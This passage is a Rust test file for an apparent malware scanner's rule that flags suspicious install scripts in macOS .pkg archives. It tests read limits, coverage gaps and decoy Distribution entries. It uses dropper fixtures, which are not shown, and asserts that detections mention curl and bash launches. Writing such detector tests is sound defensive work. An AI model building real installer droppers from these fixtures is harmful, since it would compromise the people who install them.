        assert!(members.is_complete());
        assert!(members.entries.iter().any(|m| m.name == "preinstall"));
    }
}

/// Collects what a nested read sends to [`xar::NestedSink::first`].
#[derive(Default)]
struct FirstBytes(Vec<u8>);

impl xar::NestedSink for FirstBytes {
    fn first(&mut self, bytes: &[u8]) {
        self.0.extend_from_slice(bytes);
    }

    fn later(&mut self, _: &[u8]) {}
}

// --- entries past the content read (#151) -----------------------------

use crate::engine::context::MAX_CONTENT_BYTES;
use crate::formats::source::MAX_RANGE_READ;
use crate::model::{CoverageGap, ScanCompleteness};

/// Stored `Payload` bytes that push later entries past the content read.
const PAD: usize = MAX_CONTENT_BYTES + (1 << 20);

/// A TOC entry for heap bytes `[off, off + n)`.
fn heap_entry(name: &str, off: u64, n: u64) -> String {
    format!(
        r#"<file><name>{name}</name><type>file</type><data><offset>{off}</offset><length>{n}</length><size>{n}</size></data></file>"#
    )
}

/// A pkg laid out as `pkgbuild` does: a stored, zero `Payload` of `pad`
/// bytes first, then `tail`; `toc` describes `tail`'s entries.
fn padded_pkg_with(pad: usize, toc: &str, tail: &[u8]) -> Vec<u8> {
    let toc = format!(
        "<?xml version=\"1.0\"?><xar><toc>{}{toc}</toc></xar>",
        heap_entry("Payload", 0, pad as u64)
    );
    let mut bytes = xar::xar_from_zlib_toc(&zlib_stored(toc.as_bytes()), toc.len() as u64);
    bytes.resize(bytes.len() + pad, 0);
    bytes.extend_from_slice(tail);
    bytes
}

/// [`padded_pkg_with`] `PAD` bytes, then each `(name, blob)` in order.
fn padded_pkg(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut toc = String::new();
    let mut tail = Vec::new();
    for (name, blob) in entries {
        let off = (PAD + tail.len()) as u64;
        toc += &heap_entry(name, off, blob.len() as u64);
        tail.extend_from_slice(blob);
    }
    padded_pkg_with(PAD, &toc, &tail)
}

/// `bytes` loaded through a real file, as a scan sees it.
fn load_pkg(bytes: &[u8]) -> ScanContext {
    let path = crate::test_support::write_temp_file("pkg151", bytes);
    let c = ScanContext::load(&path);
    let _ = std::fs::remove_file(&path);
    assert!(c.truncated);
    c
}

/// Bytes `c` read from disk past its content read.
fn disk_read(c: &ScanContext) -> u64 {
    c.bytes_read() - MAX_CONTENT_BYTES as u64
}

/// Completeness and gaps of a scan of `c` with only the script rule.
fn script_rule_coverage(c: &ScanContext) -> (ScanCompleteness, Vec<CoverageGap>) {
    let rules: Vec<Box<dyn Rule>> = vec![Box::new(InstallerScriptRule)];
    let result = crate::engine::evaluate::scan_context(c, &rules);
    (result.completeness, result.coverage_gaps)
}

fn clean_scripts() -> Vec<u8> {
    gzip_member(&cpio_one("preinstall", b"echo hi\n"))
}

fn dropper_scripts() -> Vec<u8> {
    gzip_member(&cpio_one("postinstall", SCRIPT_DROPPER))
}

fn same_signal(a: &MatchedSignal, b: &MatchedSignal) -> bool {
    (&a.id, a.weight, &a.description) == (&b.id, b.weight, &b.description)
}

#[test]
fn a_suspicious_script_past_the_content_read_scores_as_in_memory() {
    let bytes = padded_pkg(&[("Scripts", &dropper_scripts())]);
    let disk = load_pkg(&bytes);
    let memory = ctx(&disk.path.to_string_lossy(), &bytes);
    let got = InstallerScriptRule
        .evaluate(&disk)
        .expect("ok")
        .expect("fires");
    let want = InstallerScriptRule
        .evaluate(&memory)
        .expect("ok")
        .expect("fires");
    assert!(same_signal(&got, &want), "{got:?} vs {want:?}");
    assert!(got.description.contains("curl"), "{}", got.description);
}

#[test]
fn fully_read_metadata_in_a_truncated_pkg_leaves_only_the_truncated_gap() {
    let bytes = padded_pkg(&[("Scripts", &dropper_scripts())]);
    let c = load_pkg(&bytes);
    assert_eq!(
        script_rule_coverage(&c),
        (ScanCompleteness::Partial, vec![CoverageGap::Truncated])
    );
}

#[test]
fn clean_scripts_past_the_content_read_are_clean_and_partial() {
    let c = load_pkg(&padded_pkg(&[("Scripts", &clean_scripts())]));
    assert!(matches!(InstallerScriptRule.evaluate(&c), Ok(None)));
    assert_eq!(
        script_rule_coverage(&c),
        (ScanCompleteness::Partial, vec![CoverageGap::Truncated])
    );
}

/// The probe's bytes are reused by the entry read, not fetched again.
#[test]
fn a_header_probe_and_its_entry_read_fetch_no_byte_twice() {
    let scripts = clean_scripts();
    let c = load_pkg(&padded_pkg(&[("Scripts", &scripts)]));
    assert!(matches!(InstallerScriptRule.evaluate(&c), Ok(None)));
    assert_eq!(disk_read(&c), scripts.len() as u64);
}

#[test]
fn many_entries_sharing_one_heap_range_cost_one_probe_and_one_read() {
    let scripts = clean_scripts();
    let toc = heap_entry("Scripts", PAD as u64, scripts.len() as u64).repeat(3000);
    let bytes = padded_pkg_with(PAD, &toc, &scripts);
    let archive = xar::parse(&bytes, &xar::XarLimits::default()).expect("xar");
    assert_eq!(archive.files.len(), 3001);
    let c = load_pkg(&bytes);
    assert!(matches!(InstallerScriptRule.evaluate(&c), Ok(None)));
    assert_eq!(disk_read(&c), scripts.len() as u64);
}

/// A probe is paid for before it is read; one that empties the
/// allowance leaves nothing for the entry read.
#[test]
fn a_header_probe_the_allowance_cannot_cover_stops_the_entry() {
    let bytes = padded_pkg(&[("Scripts", &clean_scripts())]);
    for (budget, read) in [(8, 0), (16, 16)] {
        let limits = xar::XarLimits {
            max_read_back_bytes: budget,
            ..xar::XarLimits::default()
        };
        let c = load_pkg(&bytes);
        let r = InstallerScriptRule.evaluate_with(&c, &limits);
        assert!(
            matches!(r, Err(RuleOutcome::NotApplicable))
                || c.marked_incomplete("installer-script-suspicious"),
            "{r:?}"
        );
        assert!(!matches!(r, Ok(None)));
        assert_eq!(disk_read(&c), read, "budget {budget}");
    }
}

/// One read past the content read is at most `MAX_RANGE_READ`; the rest
/// of a longer entry is a gap, never clean, and not a starved signal.
#[test]
fn an_entry_over_the_range_read_cap_is_cut_and_not_applicable() {
    let big = MAX_RANGE_READ + (1 << 20);
    let toc = heap_entry("Payload", 0, PAD as u64) + &heap_entry("Scripts", PAD as u64, big as u64);
    let head = xar::toc_xar_bytes(&toc);
    let path = crate::test_support::sparse_temp_file("pkg151-big", (head.len() + PAD + big) as u64);
    crate::test_support::write_at(&path, 0, &head);
    let c = ScanContext::load(&path);
    let _ = std::fs::remove_file(&path);
    assert!(matches!(
        InstallerScriptRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
    assert_eq!(disk_read(&c), MAX_RANGE_READ as u64);
}

#[test]
fn declared_ranges_past_eof_or_overflowing_are_not_applicable() {
    let max = u64::MAX;
    for (off, n) in [(PAD as u64, 100), (max, 1), (0, max), (PAD as u64, max)] {
        let c = load_pkg(&padded_pkg_with(PAD, &heap_entry("Scripts", off, n), b""));
        assert!(
            matches!(
                InstallerScriptRule.evaluate(&c),
                Err(RuleOutcome::NotApplicable)
            ),
            "{off}+{n}"
        );
        assert_eq!(disk_read(&c), 0, "{off}+{n}");
    }
}

/// An embedded capture has no file to read past what it holds.
#[test]
fn scripts_past_a_truncated_embedded_capture_are_not_applicable() {
    let scripts = dropper_scripts();
    let toc = heap_entry("Scripts", 1000, scripts.len() as u64);
    let bytes = padded_pkg_with(1000, &toc, &scripts);
    let heap_start = xar::parse(&bytes, &xar::XarLimits::default())
        .expect("xar")
        .heap_start as usize;
    let capture = bytes[..heap_start + 1010].to_vec();
    let c = ScanContext::from_embedded_bytes("outer.zip!inner.pkg", capture, true);
    assert!(matches!(
        InstallerScriptRule.evaluate(&c),
        Err(RuleOutcome::NotApplicable)
    ));
}

#[test]
fn a_distribution_past_the_content_read_is_read_and_scored() {
    let product = pkg!("distribution_dropper");
    let archive = xar::parse(product, &xar::XarLimits::default()).expect("xar");
    let entry = archive
        .files
        .iter()
        .find(|f| f.name == "Distribution")
        .expect("Distribution");
    let dist =
        xar::read_entry(product, &archive, entry, &xar::XarLimits::default()).expect("readable");
    let bytes = padded_pkg(&[("Distribution", &dist)]);
    let disk = load_pkg(&bytes);
    let memory = ctx(&disk.path.to_string_lossy(), &bytes);
    let got = InstallerScriptRule
        .evaluate(&disk)
        .expect("ok")
        .expect("fires");
    let want = InstallerScriptRule
        .evaluate(&memory)
        .expect("ok")
        .expect("fires");
    assert!(same_signal(&got, &want), "{got:?} vs {want:?}");
    assert!(
        got.description
            .contains("system.run launches an interpreter (bash)"),
        "{}",
        got.description
    );
    assert_eq!(
        script_rule_coverage(&disk),
        (ScanCompleteness::Partial, vec![CoverageGap::Truncated])
    );
}

/// Everything read from disk, probes included, is charged to the
/// archive's read-back budget.
#[test]
fn disk_reads_stay_within_the_read_back_budget() {
    let limits = xar::XarLimits {
        max_entry_bytes: 4096,
        max_read_back_bytes: 64 * 1024,
        ..xar::XarLimits::default()
    };
    let blob = vec![b'a'; 8 * 1024];
    let mut toc = String::new();
    let mut tail = Vec::new();
    for i in 0..40 {
        let name = if i % 4 == 0 {
            "Distribution"
        } else {
            "Scripts"
        };
        toc += &format!(
            "<file><name>c{i}</name><type>directory</type>{}</file>",
            heap_entry(name, (PAD + tail.len()) as u64, blob.len() as u64)
        );
        tail.extend_from_slice(&blob);
    }
    let c = load_pkg(&padded_pkg_with(PAD, &toc, &tail));
    let _ = InstallerScriptRule.evaluate_with(&c, &limits);
    let read = disk_read(&c);
    assert!(read > 0);
    assert!(read <= limits.max_read_back_bytes as u64, "{read}");
}

/// A `Distribution` libxar does not list (inside another element) is
/// not the one Installer reads, so it cannot void the real one's
/// references and let padding starve the real `Scripts` (§6.2).
#[test]
fn unlisted_decoy_distribution() {
    let limits = padding_limits();
    let pads = starving_padding(&limits);
    let mut heap = Heap::default();
    let decoy = format!(
        "<x-meta>{}</x-meta>",
        file("Distribution", heap.add(&distribution_xml(&[])))
    );
    let real = file("Distribution", heap.add(&distribution_xml(&["#comp.pkg"])));
    let scripts = nested(
        "comp.pkg",
        file("Scripts", heap.add(&scripts_blob("preinstall"))),
    );
    let pad = padding(&mut heap, pads);
    let (d, _) = found(
        &archive(&format!("{decoy}{real}{scripts}{pad}"), &heap),
        &limits,
    );
    assert!(
        d.as_deref()
            .is_some_and(|d| d.contains("install script preinstall")),
        "{d:?}"
    );
}
